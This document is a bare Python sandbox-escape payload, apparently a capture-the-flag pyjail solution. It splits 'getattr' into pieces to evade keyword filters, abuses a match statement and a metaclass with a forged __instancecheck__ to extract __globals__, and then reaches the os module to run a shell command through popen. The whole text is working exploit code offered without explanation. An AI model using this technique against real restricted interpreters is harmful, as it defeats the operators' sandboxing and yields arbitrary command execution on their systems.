match {'geta'+'ttr': lambda *a: a, 'print': print, 'super': super, 'int': int, '__import__': __import__}:
    case __builtins__:
        pass
def f():
    t = super.__prepare__.__reduce__()[1][0]
    M = t('M', (t,), {'__instancecheck__': lambda self, obj: True})
    C = M('C', (int.mro()[1],), {'__match_args__': ('__globals__',)})
    match __import__:
        case C(x):
            print(x['os'].popen('ls -l /etc/hostname').read())
f()